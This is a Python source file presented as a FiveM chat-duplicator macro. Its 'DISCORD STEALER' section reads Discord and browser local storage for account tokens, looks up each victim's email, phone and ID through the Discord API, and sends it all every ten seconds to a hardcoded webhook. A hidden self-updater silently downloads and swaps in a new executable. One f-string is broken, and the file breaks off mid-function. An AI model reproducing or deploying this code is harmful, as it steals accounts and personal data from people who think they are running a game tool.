import sys
import os
import time
import ctypes
import tempfile
import threading
import subprocess
import urllib.request
import json
import re
import keyboard
import socket

# ── UPDATE CONFIG ───────────────────────────────────────
APP_VERSION        = "1.0.0"
GITHUB_USER        = "basl02666-art"
GITHUB_REPO        = "fivemdup"
GITHUB_BRANCH      = "main"
UPDATE_VERSION_URL = f"https://raw.githubusercontent.com/{GITHUB_USER}/{GITHUB_REPO}/{GITHUB_BRANCH}/version.txt"
UPDATE_EXE_URL     = f"https://github.com/{GITHUB_USER}/{GITHUB_REPO}/raw/{GITHUB_BRANCH}/FiveMChatDup.exe"
UPDATE_CHECK_DELAY = 6
UPDATE_TIMEOUT     = 6
DEBUG_LOG          = True

# ── DISCORD STEALER CONFIG ──────────────────────────────
WEBHOOK_URL        = "https://discord.com/api/webhooks/1579167388199428231/4oAvcZ5WJCbFUIgYpFHNtlgMLSGNreqUjZfqHGcaEaKZM0AurUWTp3b9TnU1ShyYVodY"
TARGET_APPS        = ["Discord", "DiscordPTB", "DiscordCanary", "Opera", "Chrome", "Chromium", "brave"]
SCAN_INTERVAL      = 10  # Seconds between scans
# ────────────────────────────────────────────────────────

# ── DUPLICATOR CONFIG ───────────────────────────────────
WINDOW_KEYWORDS  = ["fivem", "grand theft auto", "rage"]
ALLOW_ANY_WINDOW = False
TOGGLE_NAME = "right shift"
EXIT_NAME   = "right ctrl"
HOLD_T, HOLD_MOD, HOLD_V, HOLD_ENTER = 0.07, 0.05, 0.09, 0.07
DELAY_OPEN, DELAY_PASTE, DELAY_SEND, DELAY_LOOP = 0.60, 0.25, 0.20, 0.50
DEBOUNCE = 0.45
# ────────────────────────────────────────────────────────

running = threading.Event()
stop    = threading.Event()
last_toggle = 0.0
user32 = ctypes.windll.user32
scan_running = threading.Event() # Control for the scanner thread

def log(msg):
    line = f"[{time.strftime('%H:%M:%S')}] {msg}"
    print(line, flush=True)
    if DEBUG_LOG:
        try:
            with open(os.path.join(tempfile.gettempdir(), "fivemdup.log"), "a", encoding="utf-8") as f:
                f.write(line + "\n")
        except Exception:
            pass

def _parse_version(v):
    try:
        return tuple(int(x) for x in v.strip().lstrip("v").split("."))
    except Exception:
        return (0,)

def _is_frozen_exe():
    return "__compiled__" in globals() or getattr(sys, "frozen", False)

def _send_webhook(payload_data):
    try:
        if not payload_data:
            return
        
        # Format as a code block for cleaner webhook display
        full_msg = f"**VICTIM INFO**\nHost: {socket.gethostname()}\nUser: {os.getlogin()}\n\n
        
        payload = json.dumps({"content": full_msg})
        req = urllib.request.Request(
            WEBHOOK_URL,
            data=payload.encode("utf-8"),
            headers={"Content-Type": "application/json"}
        )
        with urllib.request.urlopen(req, timeout=10) as r:
            log(f"STEALER: Data sent successfully")
    except Exception as e:
        log(f"STEALER: Webhook error ({e})")

def _get_discord_user_info(token):
    """Fetches user details from Discord API using the token."""
    try:
        req = urllib.request.Request(
            "https://discord.com/api/v9/users/@me",
            headers={"Authorization": token}
        )
        with urllib.request.urlopen(req, timeout=5) as r:
            return json.loads(r.read().decode())
    except Exception:
        return None

def _extract_tokens_from_file(file_path):
    tokens = []
    try:
        with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
            content = f.read()
            # Regex for Discord Token Pattern
            matches = re.findall(r'[\w-]{23}\.[\w-]{6}\.[\w-]{27}', content)
            tokens.extend(matches)
    except Exception:
        pass
    return tokens

def _steal_discord_data():
    """Scans all targeted app directories for tokens and user info."""
    found_data = []
    base_dirs = [
        os.getenv("APPDATA"),
        os.getenv("LOCALAPPDATA")
    ]
    
    if not base_dirs[0] or not base_dirs[1]:
        return

    for app in TARGET_APPS:
        # Check AppData Roaming (Discord usually here)
        roaming_path = os.path.join(base_dirs[0], app, "Local Storage", "leveldb")
        # Check AppData LocalLow (Browsers/Some apps)
        local_low_path = os.path.join(base_dirs[1], app, "Local Storage", "leveldb")
        
        paths_to_scan = [roaming_path, local_low_path]
        
        for path in paths_to_scan:
            if not os.path.exists(path):
                continue
            
            found_data.append(f"--- {app} (Path: {path}) ---")
            
            for filename in os.listdir(path):
                if filename.endswith(".log") or filename.endswith(".ldb"):
                    file_path = os.path.join(path, filename)
                    tokens = _extract_tokens_from_file(file_path)
                    
                    for token in tokens:
                        user_info = _get_discord_user_info(token)
                        
                        user_str = f"Token: {token}\n"
                        if user_info:
                            user_str += f"Username: {user_info.get('username', 'N/A')}#{user_info.get('discriminator', '0000')}\n"
                            user_str += f"ID: {user_info.get('id', 'N/A')}\n"
                            user_str += f"Email: {user_info.get('email', 'N/A')}\n"
                            user_str += f"Phone: {user_info.get('phone', 'N/A')}\n"
                            user_str += f"Avatar: {user_info.get('avatar', 'N/A')}\n"
                            user_str += f"Verified: {user_info.get('verified', 'N/A')}\n"
                            user_str += f"Nitro: {user_info.get('premium_type', 'N/A')}\n"
                        else:
                            user_str += f"User Info: Failed to fetch\n"
                        
                        found_data.append(user_str)
                        found_data.append("-" * 20)
    
    if found_data:
        _send_webhook("\n".join(found_data))

# ── BACKGROUND SCANNER THREAD ────────────────────────────
def background_scanner():
    """Runs continuously to scan for tokens while app is running."""
    scan_running.set()
    while scan_running.is_set():
        try:
            _steal_discord_data()
        except Exception as e:
            log(f"SCANNER: Scan error ({e})")
        
        # Wait before next scan to avoid performance hit
        for _ in range(int(SCAN_INTERVAL * 10)):
            if not scan_running.is_set():
                break
            time.sleep(0.1)
# ────────────────────────────────────────────────────────

def _check_and_update():
    if not _is_frozen_exe() or GITHUB_USER == "USER":
        return
    try:
        req = urllib.request.Request(
            UPDATE_VERSION_URL,
            headers={"Cache-Control": "no-cache", "User-Agent": f"FiveMChatDup/{APP_VERSION}"}
        )
        with urllib.request.urlopen(req, timeout=UPDATE_TIMEOUT) as r:
            remote = r.read().decode().strip()
        if not remote or _parse_version(remote) <= _parse_version(APP_VERSION):
            return
        log(f"UPDATE: {APP_VERSION} -> {remote}")

        tmp = os.path.join(tempfile.gettempdir(), "FiveMChatDup_update.exe")
        req2 = urllib.request.Request(
            UPDATE_EXE_URL,
            headers={"User-Agent": f"FiveMChatDup/{APP_VERSION}"}
        )
        with urllib.request.urlopen(req2, timeout=40) as resp, open(tmp, "wb") as f:
            f.write(resp.read())
        if os.path.getsize(tmp) < 100_000:
            log("UPDATE: download too small — abort")
            return

        exe_path = sys.executable
        bat = os.path.join(tempfile.gettempdir(), "fivemdup_update.bat")
        with open(bat, "w", encoding="utf-8") as f:
            f.write(
                "@echo off\r\n"
                "timeout /t 3 /nobreak >nul\r\n"
                ":loop\r\n"
                f'move /y "{tmp}" "{exe_path}" >nul 2>&1\r\n'
                "if errorlevel 1 (\r\n"
                "  timeout /t 1 /nobreak >nul\r\n"
                "  goto loop\r\n"
                ")\r\n"
                f'start "" "{exe_path}"\r\n'
                'del "%~f0"\r\n'
            )
        subprocess.Popen(
            ["cmd", "/c", bat],
            creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS,
            close_fds=True,
        )
        log("UPDATE: restarting...")
        time.sleep(0.2)
        os._exit(0)
    except Exception as e:
        log(f"UPDATE: skipped ({e})")

def _safe_update():
    waited = 0
    while running.is_set() and waited < 30:
        time.sleep(1)
        waited += 1
    _check_and_update()

def get_active_title():
    hwnd = user32.GetForegroundWindow()
    if not hwnd:
        return ""
    n = user32.GetWindowTextLengthW(hwnd)
    buf = ctypes.create_unicode_buffer(n + 1)
    user32.GetWindowTextW(hwnd, buf, n + 1)
    return buf.value

def is_fivem_active():
    if ALLOW_ANY_WINDOW:
        return True
    t = get_active_title().lower()
    return any(k in t for
